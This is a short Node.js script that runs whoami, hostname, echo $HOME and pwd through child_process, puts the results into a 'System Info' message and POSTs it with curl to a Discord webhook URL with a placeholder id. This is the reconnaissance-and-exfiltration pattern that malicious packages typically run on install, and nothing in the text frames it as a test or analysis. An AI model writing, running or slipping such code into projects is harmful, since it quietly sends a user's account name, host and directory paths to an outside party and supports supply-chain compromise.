const { exec } = require("child_process");

// Run all commands and build the message
exec("whoami", (err, whoami) => {
  exec("hostname", (err, hostname) => {
    exec("echo $HOME", (err, homeDir) => {  // Execute echo $HOME
      exec("pwd", (err, pwd) => {
        const content = `System Info:\\nOriginating: ${whoami.trim()}\\nHostname: ${hostname.trim()}\\nHome Directory: ${homeDir.trim()}\\nCurrent Directory: ${pwd.trim()}`;
        const command = `curl -X POST -H "Content-Type: application/json" -d '{"content":"${content}"}' https://discord.com/api/webhooks/123456789/example`;
        exec(command, (error, stdout, stderr) => {
          if (error) {
            console.error(error.message);
            return;
          }
          if (stderr) {
            console.log(stderr);
          }
          console.log(stdout);
        });
      });
    });
  });
});
